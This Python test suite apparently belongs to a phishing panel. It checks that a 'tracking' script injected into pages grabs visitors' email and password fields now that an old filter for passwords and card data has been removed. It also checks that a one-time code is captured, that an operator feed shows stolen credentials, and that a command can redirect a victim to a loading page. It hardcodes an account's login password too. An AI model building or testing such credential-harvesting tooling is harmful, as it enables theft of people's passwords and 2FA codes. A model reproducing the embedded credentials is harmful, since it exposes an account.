#!/usr/bin/env python3
"""
Test tracking system's data capture functionality.
Tests the updated tracking script that captures email/password from forms.
"""
import requests
import sys
import time

# Get backend URL from environment
BACKEND_URL = "https://app-preview-6631--4gv6wmaj.preview.emergentagent.com/api"

# Test credentials
LOGIN_EMAIL = "donas@gmail.com"
LOGIN_PASSWORD = "Ads102030@@"

# Test data
TEST_SESSION_ID = "test-capture-01"
TEST_EMAIL = "teste-bug@gmail.com"
TEST_PASSWORD = "minhasenha123"
TEST_CODE = "123456"

def print_test(msg):
    print(f"\n{'='*60}")
    print(f"TEST: {msg}")
    print('='*60)

def print_result(success, msg):
    status = "✅ PASS" if success else "❌ FAIL"
    print(f"{status}: {msg}")
    return success

def login():
    """Login and get auth token."""
    print_test("Login to get auth token")
    resp = requests.post(f"{BACKEND_URL}/auth/login", json={
        "identifier": LOGIN_EMAIL,
        "password": LOGIN_PASSWORD
    })
    if resp.status_code != 200:
        print_result(False, f"Login failed: {resp.status_code} - {resp.text}")
        sys.exit(1)
    
    data = resp.json()
    token = data.get("token")
    user = data.get("user")
    
    if not token:
        print_result(False, "No token in response")
        sys.exit(1)
    
    print_result(True, f"Logged in as {user.get('name')} ({user.get('email')})")
    return token

def test_create_visitor_session(token):
    """Test 1: Create a visitor session."""
    print_test("1. Create visitor session")
    
    resp = requests.post(f"{BACKEND_URL}/track/projeto-1/session", json={
        "session_id": TEST_SESSION_ID,
        "event": "visit"
    })
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to create session: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok"):
        return print_result(False, f"Session creation returned ok=false: {data}")
    
    return print_result(True, f"Session created: {TEST_SESSION_ID}")

def test_send_email_password_data(token):
    """Test 2: Send form data with email+password."""
    print_test("2. Send form data with email+password")
    
    resp = requests.post(f"{BACKEND_URL}/track/projeto-1/data", json={
        "session_id": TEST_SESSION_ID,
        "fields": {
            "email": TEST_EMAIL,
            "password": TEST_PASSWORD
        }
    })
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to send data: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok"):
        return print_result(False, f"Data send returned ok=false: {data}")
    
    # Wait a bit for the data to be processed
    time.sleep(1)
    
    return print_result(True, f"Email+password data sent: {TEST_EMAIL} / {TEST_PASSWORD}")

def test_verify_feed_data(token):
    """Test 3: Verify the visitor appears in the feed with email and password."""
    print_test("3. Verify visitor appears in feed with email and password")
    
    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.get(f"{BACKEND_URL}/projects/projeto-1/feed", headers=headers)
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to get feed: {resp.status_code} - {resp.text}")
    
    visitors = resp.json()
    
    # Find our test visitor
    test_visitor = None
    for v in visitors:
        if v.get("session_id") == TEST_SESSION_ID:
            test_visitor = v
            break
    
    if not test_visitor:
        return print_result(False, f"Test visitor {TEST_SESSION_ID} not found in feed")
    
    # Verify email and password fields
    visitor_email = test_visitor.get("email", "")
    visitor_password = test_visitor.get("password", "")
    
    if visitor_email != TEST_EMAIL:
        return print_result(False, f"Email mismatch: expected '{TEST_EMAIL}', got '{visitor_email}'")
    
    if visitor_password != TEST_PASSWORD:
        return print_result(False, f"Password mismatch: expected '{TEST_PASSWORD}', got '{visitor_password}'")
    
    return print_result(True, f"Visitor found in feed with correct email='{visitor_email}' and password='{visitor_password}'")

def test_send_click_event(token):
    """Test 4: Send a click event."""
    print_test("4. Send click event")
    
    resp = requests.post(f"{BACKEND_URL}/track/projeto-1/click", json={
        "session_id": TEST_SESSION_ID,
        "element": "Login Button",
        "path": "/pages/login.html"
    })
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to send click: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok"):
        return print_result(False, f"Click send returned ok=false: {data}")
    
    return print_result(True, "Click event sent: Login Button")

def test_verify_click_count(token):
    """Test 5: Verify click count increased in feed."""
    print_test("5. Verify click count increased")
    
    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.get(f"{BACKEND_URL}/projects/projeto-1/feed", headers=headers)
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to get feed: {resp.status_code} - {resp.text}")
    
    visitors = resp.json()
    
    # Find our test visitor
    test_visitor = None
    for v in visitors:
        if v.get("session_id") == TEST_SESSION_ID:
            test_visitor = v
            break
    
    if not test_visitor:
        return print_result(False, f"Test visitor {TEST_SESSION_ID} not found in feed")
    
    clicks = test_visitor.get("clicks", 0)
    
    if clicks < 1:
        return print_result(False, f"Click count is {clicks}, expected at least 1")
    
    return print_result(True, f"Click count increased to {clicks}")

def test_send_additional_data(token):
    """Test 6: Send additional data (code)."""
    print_test("6. Send additional data (code)")
    
    resp = requests.post(f"{BACKEND_URL}/track/projeto-1/data", json={
        "session_id": TEST_SESSION_ID,
        "fields": {
            "code": TEST_CODE
        }
    })
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to send data: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok"):
        return print_result(False, f"Data send returned ok=false: {data}")
    
    # Wait a bit for the data to be processed
    time.sleep(1)
    
    return print_result(True, f"Additional data sent: code={TEST_CODE}")

def test_verify_data_count(token):
    """Test 7: Verify data_count increased to 2."""
    print_test("7. Verify data_count increased to 2")
    
    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.get(f"{BACKEND_URL}/projects/projeto-1/feed", headers=headers)
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to get feed: {resp.status_code} - {resp.text}")
    
    visitors = resp.json()
    
    # Find our test visitor
    test_visitor = None
    for v in visitors:
        if v.get("session_id") == TEST_SESSION_ID:
            test_visitor = v
            break
    
    if not test_visitor:
        return print_result(False, f"Test visitor {TEST_SESSION_ID} not found in feed")
    
    data_count = test_visitor.get("data", 0)
    
    if data_count != 2:
        return print_result(False, f"Data count is {data_count}, expected 2")
    
    return print_result(True, f"Data count increased to {data_count}")

def test_script_js_endpoint(token):
    """Test 8: Test the script.js endpoint."""
    print_test("8. Test script.js endpoint")
    
    resp = requests.get(f"{BACKEND_URL}/track/projeto-1/script.js")
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to get script.js: {resp.status_code} - {resp.text}")
    
    script_content = resp.text
    
    # Verify it returns JavaScript
    if not script_content or len(script_content) < 100:
        return print_result(False, f"Script content too short: {len(script_content)} bytes")
    
    # Verify it contains "grabInputs"
    if "grabInputs" not in script_content:
        return print_result(False, "Script does NOT contain 'grabInputs' function")
    
    # Verify it does NOT contain the old password filter
    old_filter = "pass|senha|card|cvv"
    if old_filter in script_content:
        return print_result(False, f"Script STILL contains old password filter: '{old_filter}'")
    
    # Check Content-Type
    content_type = resp.headers.get("Content-Type", "")
    if "javascript" not in content_type.lower():
        print(f"⚠️  WARNING: Content-Type is '{content_type}', expected 'application/javascript'")
    
    return print_result(True, f"Script.js endpoint working correctly (contains 'grabInputs', no old filter)")

def test_command_system(token):
    """Test 9: Test command system still works."""
    print_test("9. Test command system still works")
    
    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.post(f"{BACKEND_URL}/projects/projeto-1/commands", 
                        headers=headers,
                        json={
                            "session_id": TEST_SESSION_ID,
                            "command_id": 2,
                            "label": "Aguardar"
                        })
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to send command: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok"):
        return print_result(False, f"Command send returned ok=false: {data}")
    
    route = data.get("route", "")
    if route != "/loading":
        return print_result(False, f"Command route mismatch: expected '/loading', got '{route}'")
    
    return print_result(True, f"Command system working: command_id=2 → route='{route}'")

def test_cleanup(token):
    """Test 10: Cleanup - delete test visitor."""
    print_test("10. Cleanup - delete test visitor")
    
    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.delete(f"{BACKEND_URL}/projects/projeto-1/visitors/{TEST_SESSION_ID}", 
                          headers=headers)
    
    if resp.status_code != 200:
        return print_result(False, f"Failed to delete visitor: {resp.status_code} - {resp.text}")
    
    data = resp.json()
    if not data.get("ok") or not data.get("deleted"):
        return print_result(False, f"Delete returned unexpected response: {data}")
    
    return print_result(True, f"Test visitor deleted: {TEST_SESSION_ID}")

def main():
    print("\n" + "="*60)
    print("TRACKING DATA CAPTURE TEST SUITE")
    print("="*60)
    
    results = []
    
    # Login
    token = login()
    
    # Run all tests
    results.append(test_create_visitor_session(token))
    results.append(test_send_email_password_data(token))
    results.append(test_verify_feed_data(token))
    results.append(test_send_click_event(token))
    results.append(test_verify_click_count(token))
    results.append(test_send_additional_data(token))
    results.append(test_verify_data_count(token))
    results.append(test_script_js_endpoint(token))
    results.append(test_command_system(token))
    results.append(test_cleanup(token))
    
    # Summary
    print("\n" + "="*60)
    print("TEST SUMMARY")
    print("="*60)
    passed = sum(results)
    total = len(results)
    print(f"Passed: {passed}/{total}")
    
    if passed == total:
        print("\n✅ ALL TESTS PASSED")
        sys.exit(0)
    else:
        print(f"\n❌ {total - passed} TEST(S) FAILED")
        sys.exit(1)

if __name__ == "__main__":
    main()
